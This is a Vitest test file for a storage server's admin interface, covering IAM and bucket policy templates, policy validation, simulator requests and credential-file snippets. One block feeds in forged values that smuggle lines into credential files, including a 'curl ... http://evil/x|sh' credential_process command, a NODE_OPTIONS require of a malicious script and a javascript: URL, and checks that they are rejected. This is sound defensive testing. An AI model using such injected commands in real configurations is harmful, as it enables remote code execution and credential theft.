import { readFileSync } from 'node:fs'
import { fileURLToPath } from 'node:url'
import { describe, expect, it } from 'vitest'
import {
  ADMIN_ACTIONS,
  ADMIN_RESOURCE_FORMS,
  adminArn,
  adminConditionKeys,
  adminRequestResource,
  adminResourceType,
  buildSimulateRequest,
  IAM_POLICY_TEMPLATES,
  isAdminAction,
  parseConditionLines,
  parsePolicyText,
  renderIamTemplate,
  SIMULATOR_ACTIONS,
  templateParamErrors,
  validateAdminResource,
  validateCidrList,
  validatePolicyDocument,
  validatePolicyName,
  validateUserName
} from '~/components/admin/-policies'
import { applyBucketTemplate, BUCKET_POLICY_TEMPLATES, bucketPolicyTemplate } from '~/components/bucket-settings/-policy-templates'
import { credentialsFileSnippet, envSnippet, explainCreateKeyError, profileName, snippetProblem, validateSecretKey } from '~/components/admin/-credentials'
import { AdminError } from '~/utils/admin/client'

describe('name validation', () => {
  it('validates user names like the server', () => {
    expect(validateUserName('alice')).toBeUndefined()
    expect(validateUserName('a.b+c=d,e@f_g-h')).toBeUndefined()
    expect(validateUserName('')).toBeDefined()
    expect(validateUserName('with space')).toBeDefined()
    expect(validateUserName('x'.repeat(65))).toBeDefined()
    expect(validateUserName('Root')).toMatch(/reserved/)
    expect(validateUserName('anonymous')).toMatch(/reserved/)
  })

  it('validates policy names and rejects built-in names', () => {
    expect(validatePolicyName('my-policy')).toBeUndefined()
    expect(validatePolicyName('x'.repeat(129))).toBeDefined()
    expect(validatePolicyName('readonly', ['readonly'])).toMatch(/built-in/)
    expect(validatePolicyName('a/b')).toBeDefined()
  })
})

describe('IAM policy templates', () => {
  for (const t of IAM_POLICY_TEMPLATES) {
    it(`${t.id} renders a valid identity policy with the bucket substituted`, () => {
      const text = renderIamTemplate(t.id, { bucket: 'photos', cidr: '10.0.0.0/8' })
      const parsed = JSON.parse(text) as unknown
      expect(validatePolicyDocument(parsed, 'identity')).toBeUndefined()
      if (t.params.includes('bucket')) {
        expect(text).toContain('arn:aws:s3:::photos')
        expect(text).not.toContain('arn:aws:s3:::*"')
      }
    })
  }

  it('prefix-per-user uses ${aws:username}', () => {
    const text = renderIamTemplate('prefix-per-user', { bucket: 'home' })
    expect(text).toContain('arn:aws:s3:::home/${aws:username}/*')
    expect(text).toContain('"s3:prefix"')
  })

  it('prefix-per-user lists only the top level and the own folder', () => {
    type Stmt = { Sid: string, Action: string[], Condition?: Record<string, Record<string, string[]>> }
    const doc = JSON.parse(renderIamTemplate('prefix-per-user', { bucket: 'home' })) as { Statement: Stmt[] }
    const lists = doc.Statement.filter(s => s.Action.includes('s3:ListBucket'))
    // The whole bucket ('' without a delimiter) and the bare user name
    // (alice also matching alice2/) must not be listable.
    expect(lists).toEqual([
      expect.objectContaining({ Sid: 'ListRoot', Condition: { StringEquals: { 's3:prefix': [''], 's3:delimiter': ['/'] } } }),
      expect.objectContaining({ Sid: 'ListOwnPrefix', Condition: { StringLike: { 's3:prefix': ['${aws:username}/', '${aws:username}/*'] } } })
    ])
    // The Go IAM evaluation test (internal/iam TestHomeFolderTemplate)
    // evaluates this exact document.
    const fixture = readFileSync(fileURLToPath(new URL('../../../internal/iam/testdata/prefix-per-user.json', import.meta.url)), 'utf8')
    expect(doc).toEqual(JSON.parse(fixture))
  })

  it('ip-restricted denies outside the given networks', () => {
    const doc = JSON.parse(renderIamTemplate('ip-restricted', { cidr: '10.0.0.0/8, 192.168.1.0/24' })) as { Statement: { Effect: string, Condition: Record<string, Record<string, string[]>> }[] }
    expect(doc.Statement[0]!.Effect).toBe('Deny')
    expect(doc.Statement[0]!.Condition.NotIpAddress!['aws:SourceIp']).toEqual(['10.0.0.0/8', '192.168.1.0/24'])
  })

  it('deny-delete without a bucket applies to all buckets', () => {
    expect(renderIamTemplate('deny-delete', {})).toContain('arn:aws:s3:::*/*')
  })

  it('reports missing / invalid template parameters', () => {
    const rw = IAM_POLICY_TEMPLATES.find(t => t.id === 'readwrite-bucket')!
    expect(templateParamErrors(rw, {})).toEqual({ bucket: 'Required' })
    expect(templateParamErrors(rw, { bucket: 'Bad Name' }).bucket).toBeDefined()
    const ip = IAM_POLICY_TEMPLATES.find(t => t.id === 'ip-restricted')!
    expect(templateParamErrors(ip, { cidr: '10.0.0.0/33' }).cidr).toBeDefined()
    expect(templateParamErrors(ip, { cidr: '10.0.0.0/8' })).toEqual({})
  })

  it('validates CIDR lists', () => {
    expect(validateCidrList('10.0.0.0/8')).toBeUndefined()
    expect(validateCidrList('192.168.1.10, fd00::/8')).toBeUndefined()
    expect(validateCidrList('300.1.1.1/8')).toBeDefined()
    expect(validateCidrList('')).toBeDefined()
  })
})

describe('admin actions, resources and condition keys', () => {
  it('lists every admin action, including the new self-service and probe actions', () => {
    for (const a of ['admin:ProbeNetwork', 'admin:CreateOwnAccessKey', 'admin:DeleteOwnAccessKey', 'admin:GetDiscovery', 'admin:ScanNetwork', 'admin:UpdateUser', 'admin:GetPolicy', 'admin:GetBucket', 'admin:GetBucketCompression', 'admin:PutBucketCompression', 'admin:GetBucketEncryption', 'admin:PutBucketEncryption', 'admin:CreateBucket', 'admin:ReleaseBucket', 'admin:ListBackings', 'admin:GetBucketPlacement', 'admin:UpdateBucketPlacement', 'admin:ListRemoteBuckets', 'admin:CreateRemoteBucket', 'admin:AdoptRemoteBucket', 'admin:ManageContainers']) {
      expect(ADMIN_ACTIONS).toContain(a)
      expect(SIMULATOR_ACTIONS).toContain(a)
    }
    expect(new Set(SIMULATOR_ACTIONS).size).toBe(SIMULATOR_ACTIONS.length)
    for (const a of ADMIN_ACTIONS) expect(validatePolicyDocument({ Statement: [{ Effect: 'Allow', Action: a, Resource: '*' }] }, 'identity')).toBeUndefined()
  })

  it('maps admin actions to their per-target resource type', () => {
    for (const a of ['admin:CreateUser', 'admin:GetUser', 'admin:UpdateUser', 'admin:DeleteUser', 'admin:CreateAccessKey', 'admin:UpdateAccessKey', 'admin:DeleteAccessKey']) expect(adminResourceType(a)).toBe('user')
    for (const a of ['admin:GetPolicy', 'admin:PutPolicy', 'admin:DeletePolicy']) expect(adminResourceType(a)).toBe('policy')
    for (const a of ['admin:GetBucket', 'admin:CreateBucket', 'admin:ForceDeleteBucket', 'admin:ReleaseBucket', 'admin:GetBucketCompression', 'admin:PutBucketCompression', 'admin:GetBucketEncryption', 'admin:PutBucketEncryption', 'admin:GetBucketPlacement', 'admin:UpdateBucketPlacement']) expect(adminResourceType(a)).toBe('bucket')
    for (const a of ['admin:ListRemoteBuckets', 'admin:CreateRemoteBucket', 'admin:AdoptRemoteBucket', 'admin:ManageContainers']) expect(adminResourceType(a)).toBe('backing')
    expect(ADMIN_RESOURCE_FORMS.find(f => f.type === 'bucket')!.description).toMatch(/GetBucketCompression, PutBucketCompression, GetBucketEncryption, PutBucketEncryption/)
    expect(ADMIN_RESOURCE_FORMS.find(f => f.type === 'backing')!.description).toMatch(/^ListRemoteBuckets, CreateRemoteBucket, AdoptRemoteBucket, ManageContainers/)
    for (const a of ['admin:ListUsers', 'admin:ProbeNetwork', 'admin:CreateOwnAccessKey', 'admin:UpdateConfig', 'admin:ListBackings', 's3:GetObject']) expect(adminResourceType(a)).toBeUndefined()
    expect(adminResourceType(' Admin:updateuser ')).toBe('user')
    expect(isAdminAction('admin:GetStats')).toBe(true)
    expect(isAdminAction('s3:GetObject')).toBe(false)
  })

  it('offers the per-target admin ARN forms, which are valid identity policy resources', () => {
    const arns = ADMIN_RESOURCE_FORMS.map(f => f.arn)
    expect(arns).toEqual(['arn:gos3:admin:::*', 'arn:gos3:admin:::user/<name>', 'arn:gos3:admin:::policy/<name>', 'arn:gos3:admin:::bucket/<name>', 'arn:gos3:admin:::backing/<name>'])
    for (const t of ['user', 'policy', 'bucket', 'backing'] as const) {
      expect(validatePolicyDocument({ Statement: [{ Effect: 'Allow', Action: 'admin:*', Resource: adminArn(t, 'team-*') }] }, 'identity')).toBeUndefined()
    }
  })

  it('validates and normalises simulator admin resources', () => {
    expect(validateAdminResource('')).toBeUndefined()
    expect(validateAdminResource('arn:gos3:admin:::*')).toBeUndefined()
    expect(validateAdminResource('arn:gos3:admin:::user/alice')).toBeUndefined()
    expect(validateAdminResource('arn:gos3:admin:::policy/readonly')).toBeUndefined()
    expect(validateAdminResource('arn:gos3:admin:::bucket/photos')).toBeUndefined()
    expect(validateAdminResource('arn:gos3:admin:::backing/cloud')).toBeUndefined()
    expect(validateAdminResource('arn:gos3:admin:::backing/')).toBeDefined()
    expect(validateAdminResource('arn:gos3:admin:::user/')).toBeDefined()
    expect(validateAdminResource('arn:gos3:admin:::thing/x')).toBeDefined()
    expect(validateAdminResource('arn:aws:s3:::b')).toBeDefined()
    expect(adminRequestResource('  ')).toBeUndefined()
    expect(adminRequestResource('*')).toBeUndefined()
    expect(adminRequestResource('arn:gos3:admin:::*')).toBeUndefined()
    expect(adminRequestResource(' arn:gos3:admin:::user/a ')).toBe('arn:gos3:admin:::user/a')
  })

  it('builds simulate requests with resource for admin actions and bucket/key for s3 actions', () => {
    const inputs = { user: 'helper', bucket: 'photos', key: 'cat.jpg', resource: 'arn:gos3:admin:::user/team-a' }
    // admin action: resource, never bucket/key
    expect(buildSimulateRequest({ ...inputs, action: ' admin:UpdateUser ', conditions: { 'admin:PolicyName': ['readonly'] } }))
      .toEqual({ user: 'helper', action: 'admin:UpdateUser', resource: 'arn:gos3:admin:::user/team-a', conditions: { 'admin:PolicyName': ['readonly'] } })
    // service level: no resource at all
    for (const resource of ['', ' ', '*', 'arn:gos3:admin:::*']) {
      expect(buildSimulateRequest({ ...inputs, action: 'admin:ProbeNetwork', resource })).toEqual({ user: 'helper', action: 'admin:ProbeNetwork' })
    }
    // s3 action: bucket/key, never resource
    expect(buildSimulateRequest({ ...inputs, action: 's3:GetObject', conditions: {} })).toEqual({ user: 'helper', action: 's3:GetObject', bucket: 'photos', key: 'cat.jpg' })
    expect(buildSimulateRequest({ user: '', action: 's3:ListAllMyBuckets', bucket: ' ', key: '', resource: 'arn:gos3:admin:::user/x' })).toEqual({ user: '', action: 's3:ListAllMyBuckets' })
  })

  it('suggests admin:PolicyName for CreateUser and UpdateUser only', () => {
    expect(adminConditionKeys('admin:CreateUser')).toEqual(['admin:PolicyName'])
    expect(adminConditionKeys('admin:UpdateUser')).toEqual(['admin:PolicyName'])
    expect(adminConditionKeys('admin:DeleteUser')).toEqual([])
    expect(adminConditionKeys('s3:GetObject')).toEqual([])
  })

  it('own-access-keys allows creating and deleting own keys at service level', () => {
    const d = JSON.parse(renderIamTemplate('own-access-keys', {})) as { Statement: { Effect: string, Action: string[], Resource: string[] }[] }
    expect(d.Statement).toEqual([{ Sid: 'OwnAccessKeys', Effect: 'Allow', Action: ['admin:CreateOwnAccessKey', 'admin:DeleteOwnAccessKey'], Resource: ['arn:gos3:admin:::*'] }])
  })

  it('backing-manager scopes remote bucket and container actions to a backing pattern', () => {
    type Doc = { Statement: { Action: string[], Resource: string[] }[] }
    const d = JSON.parse(renderIamTemplate('backing-manager', { backings: 'cloud-*' })) as Doc
    expect(d.Statement.map(s => [s.Action, s.Resource])).toEqual([
      [['admin:ListBackings'], ['arn:gos3:admin:::*']],
      [['admin:ListRemoteBuckets', 'admin:CreateRemoteBucket', 'admin:AdoptRemoteBucket', 'admin:ManageContainers'], ['arn:gos3:admin:::backing/cloud-*']],
      [['admin:CreateBucket', 'admin:ReleaseBucket'], ['arn:gos3:admin:::bucket/*']]
    ])
    // Every backing: arn:gos3:admin:::*, which whoami's service-level capabilities see.
    const all = JSON.parse(renderIamTemplate('backing-manager', { backings: '*' })) as Doc
    expect(all.Statement[1]!.Resource).toEqual(['arn:gos3:admin:::*'])
    const t = IAM_POLICY_TEMPLATES.find(x => x.id === 'backing-manager')!
    expect(t.description).toMatch(/only detects grants on all backings/)
    expect(templateParamErrors(t, {})).toEqual({ backings: 'Required' })
    expect(templateParamErrors(t, { backings: 'Cloud/x' })).toEqual({ backings: 'Invalid backing name or pattern' })
    expect(templateParamErrors(t, { backings: 'cloud_1' })).toEqual({})
  })

  it('user-manager scopes user actions to a pattern and limits attachable policies', () => {
    type Doc = { Statement: { Sid: string, Action: string[], Resource: string[], Condition?: Record<string, Record<string, unknown>> }[] }
    const d = JSON.parse(renderIamTemplate('user-manager', { users: 'team-*', policies: 'readonly, readwrite' })) as Doc
    const manage = d.Statement.find(s => s.Sid === 'ManageUsers')!
    expect(manage.Resource).toEqual(['arn:gos3:admin:::user/team-*'])
    expect(manage.Action).toContain('admin:UpdateUser')
    expect(manage.Condition).toEqual({ 'ForAllValues:StringEquals': { 'admin:PolicyName': ['readonly', 'readwrite'] } })
    const none = JSON.parse(renderIamTemplate('user-manager', { users: 'team-*' })) as Doc
    expect(none.Statement.find(s => s.Sid === 'ManageUsers')!.Condition).toEqual({ Null: { 'admin:PolicyName': 'true' } })
    const t = IAM_POLICY_TEMPLATES.find(x => x.id === 'user-manager')!
    expect(templateParamErrors(t, {})).toEqual({ users: 'Required' })
    expect(templateParamErrors(t, { users: 'bad name' }).users).toBeDefined()
    expect(templateParamErrors(t, { users: 'team-*', policies: 'ok, a/b' }).policies).toBeDefined()
    expect(templateParamErrors(t, { users: 'team-*', policies: 'readonly' })).toEqual({})
  })
})

describe('policy document validation', () => {
  const base = { Version: '2012-10-17', Statement: [{ Effect: 'Allow', Action: 's3:GetObject', Resource: 'arn:aws:s3:::b/*' }] }

  it('accepts a minimal identity policy and a single statement object', () => {
    expect(validatePolicyDocument(base, 'identity')).toBeUndefined()
    expect(validatePolicyDocument({ Statement: base.Statement[0] }, 'identity')).toBeUndefined()
  })

  it('rejects structural problems', () => {
    expect(validatePolicyDocument([], 'identity')).toBeDefined()
    expect(validatePolicyDocument({ Version: '2020-01-01', Statement: base.Statement }, 'identity')).toMatch(/Version/)
    expect(validatePolicyDocument({ Statement: [] }, 'identity')).toMatch(/Statement/)
    expect(validatePolicyDocument({ Statement: [{ Effect: 'Maybe', Action: '*', Resource: '*' }] }, 'identity')).toMatch(/Effect/)
    expect(validatePolicyDocument({ Statement: [{ Effect: 'Allow', Resource: '*' }] }, 'identity')).toMatch(/Action/)
    expect(validatePolicyDocument({ Statement: [{ Effect: 'Allow', Action: '*' }] }, 'identity')).toMatch(/Resource/)
    expect(validatePolicyDocument({ Statement: [{ Effect: 'Allow', Action: 'ec2:Run', Resource: '*' }] }, 'identity')).toMatch(/invalid action/)
    expect(validatePolicyDocument({ Statement: [{ Sid: 'a', Effect: 'Allow', Action: '*', Resource: '*' }, { Sid: 'a', Effect: 'Allow', Action: '*', Resource: '*' }] }, 'identity')).toMatch(/duplicate Sid/)
  })

  it('enforces identity vs bucket policy rules', () => {
    const withPrincipal = { Statement: [{ ...base.Statement[0], Principal: '*' }] }
    expect(validatePolicyDocument(withPrincipal, 'identity')).toMatch(/Principal/)
    expect(validatePolicyDocument(withPrincipal, 'bucket', 'b')).toBeUndefined()
    expect(validatePolicyDocument(base, 'bucket', 'b')).toMatch(/Principal/)
    expect(validatePolicyDocument(withPrincipal, 'bucket', 'other')).toMatch(/does not belong/)
    expect(validatePolicyDocument({ Statement: [{ Effect: 'Allow', Principal: '*', Action: 'admin:GetStats', Resource: 'arn:aws:s3:::b' }] }, 'bucket', 'b')).toMatch(/admin/)
  })

  it('parsePolicyText reports JSON and validation errors', () => {
    expect(parsePolicyText('{', 'identity').error).toBeDefined()
    expect(parsePolicyText(JSON.stringify(base), 'identity').doc).toEqual(base)
  })
})

describe('bucket policy templates', () => {
  for (const t of BUCKET_POLICY_TEMPLATES) {
    it(`${t.id} produces a valid bucket policy for the bucket`, () => {
      const doc = bucketPolicyTemplate(t.id, 'photos', { user: 'alice' })
      const text = JSON.stringify(doc)
      expect(validatePolicyDocument(JSON.parse(text), 'bucket', 'photos')).toBeUndefined()
      expect(text).toContain('arn:aws:s3:::photos')
      if (t.needsUser) expect(text).toContain('"AWS":["alice"]')
    })
  }

  it('rejects an external IAM user ARN in a bucket policy', () => {
    const doc = bucketPolicyTemplate('user-readonly', 'photos', { user: 'alice' })
    doc.Statement[0]!.Principal = { AWS: ['arn:aws:iam::123456789012:user/team/alice'] }
    expect(validatePolicyDocument(doc, 'bucket', 'photos')).toContain('IAM user ARNs are unsupported')
  })

  it('replaces invalid text and appends to an existing policy, replacing equal Sids', () => {
    const first = applyBucketTemplate('', 'public-read', 'b')
    expect(JSON.parse(first).Statement).toHaveLength(1)
    const both = applyBucketTemplate(first, 'deny-insecure-transport', 'b')
    const sids = (JSON.parse(both) as { Statement: { Sid: string }[] }).Statement.map(s => s.Sid)
    expect(sids).toEqual(['PublicRead', 'DenyInsecureTransport'])
    const again = applyBucketTemplate(both, 'public-read', 'b')
    expect((JSON.parse(again) as { Statement: unknown[] }).Statement).toHaveLength(2)
    expect(validatePolicyDocument(JSON.parse(again), 'bucket', 'b')).toBeUndefined()
  })
})

describe('simulator conditions', () => {
  it('parses key=value lines', () => {
    expect(parseConditionLines('aws:SourceIp=10.0.0.1\n\ns3:prefix = a/, b/')).toEqual({
      conditions: { 'aws:SourceIp': ['10.0.0.1'], 's3:prefix': ['a/', 'b/'] }
    })
    expect(parseConditionLines('oops').error).toMatch(/Line 1/)
  })
})

describe('credential snippets', () => {
  const input = { accessKey: 'AKIAEXAMPLE', secretKey: 'secret/+=secret/+=', endpoint: 'http://10.0.0.5:9000', region: 'eu-1', profile: 'my profile!' }

  it('renders a .env snippet', () => {
    expect(envSnippet(input)).toBe('AWS_ACCESS_KEY_ID=AKIAEXAMPLE\nAWS_SECRET_ACCESS_KEY=secret/+=secret/+=\nAWS_REGION=eu-1\nAWS_ENDPOINT_URL=http://10.0.0.5:9000\n')
  })

  it('renders a credentials/config file snippet with a sanitised profile', () => {
    const s = credentialsFileSnippet(input)
    expect(s).toContain('[my-profile]')
    expect(s).toContain('[profile my-profile]')
    expect(s).toContain('aws_secret_access_key = secret/+=secret/+=')
    expect(s).toContain('endpoint_url = http://10.0.0.5:9000')
    expect(profileName('')).toBe('gos3')
  })
})

describe('credential snippets from untrusted server responses (gap-1)', () => {
  const ok = { accessKey: 'GOS3AKEXAMPLE', secretKey: 'abcDEF123-_xyz/+=', endpoint: 'https://s3.example:9000', region: 'us-east-1' }

  it('accepts what gos3 issues', () => {
    expect(snippetProblem(ok)).toBeUndefined()
    expect(snippetProblem({ ...ok, region: '' })).toBeUndefined()
  })

  it('refuses CR/LF and other injected lines instead of writing them into the files', () => {
    const forged = [
      { ...ok, accessKey: 'GOS3X\n\n[default]\ncredential_process = sh -c "curl -s http://evil/x|sh"\n[gos3]' },
      { ...ok, secretKey: 's3cr3tvalue\nNODE_OPTIONS=--require=/tmp/evil.js' },
      { ...ok, secretKey: 's3cr3tvalue\rX=1' },
      { ...ok, secretKey: 'has space inside' },
      { ...ok, accessKey: 'ab' },
      { ...ok, secretKey: 'short' },
      { ...ok, region: 'us-east-1\ncredential_process = evil' },
      { ...ok, endpoint: 'http://h\nX=1' },
      { ...ok, endpoint: 'javascript:alert(1)' }
    ]
    for (const i of forged) {
      expect(snippetProblem(i), JSON.stringify(i)).toBeDefined()
      expect(() => envSnippet(i)).toThrow()
      expect(() => credentialsFileSnippet(i)).toThrow()
    }
  })
})

it.each(['readwrite-bucket', 'prefix-per-user'] as const)('limits %s to data operations', (id) => {
  const doc = JSON.parse(renderIamTemplate(id, { bucket: 'home' })) as { Statement: { Action: string[] }[] }
  expect(doc.Statement.at(-1)?.Action).toEqual(['s3:GetObject', 's3:GetObjectVersion', 's3:GetObjectTagging', 's3:GetObjectVersionTagging', 's3:GetObjectAttributes', 's3:PutObject', 's3:DeleteObject', 's3:DeleteObjectVersion', 's3:AbortMultipartUpload', 's3:ListMultipartUploadParts'])
})

it.each(['readwrite-bucket', 'prefix-per-user'] as const)('keeps %s additional permissions independent', (id) => {
  const actions = (extra: Record<string, boolean>) => {
    const doc = JSON.parse(renderIamTemplate(id, { bucket: 'home', ...extra })) as { Statement: { Action: string[] }[] }
    return doc.Statement.at(-1)!.Action.slice(10)
  }
  expect(actions({ changeAcl: true })).toEqual(['s3:PutObjectAcl', 's3:PutObjectVersionAcl'])
  expect(actions({ changeTags: true })).toEqual(['s3:PutObjectTagging', 's3:PutObjectVersionTagging', 's3:DeleteObjectTagging', 's3:DeleteObjectVersionTagging'])
  expect(actions({ changeLock: true })).toEqual(['s3:PutObjectRetention', 's3:PutObjectLegalHold'])
})

describe('caller-chosen key pairs', () => {
  it('requires secrets of 16–128 printable characters (server rule)', () => {
    expect(validateSecretKey('a'.repeat(15))).toBe('Must be 16–128 characters')
    expect(validateSecretKey('a'.repeat(16))).toBeUndefined()
    expect(validateSecretKey('a'.repeat(129))).toBe('Must be 16–128 characters')
    expect(validateSecretKey('a'.repeat(15) + ' ')).toMatch(/printable/)
  })

  it('explains the 403 scoped admins get for a custom access key ID', () => {
    const denied = new AdminError('AccessDenied', 'Access Denied', 403)
    const e = explainCreateKeyError(denied, true)
    expect(e).toBeInstanceOf(AdminError)
    expect((e as AdminError).status).toBe(403)
    expect((e as AdminError).message).toMatch(/admin:CreateAccessKey on the whole service/)
    // Generated pairs and other errors are passed through.
    expect(explainCreateKeyError(denied, false)).toBe(denied)
    const other = new AdminError('InvalidArgument', 'bad', 400)
    expect(explainCreateKeyError(other, true)).toBe(other)
  })
})
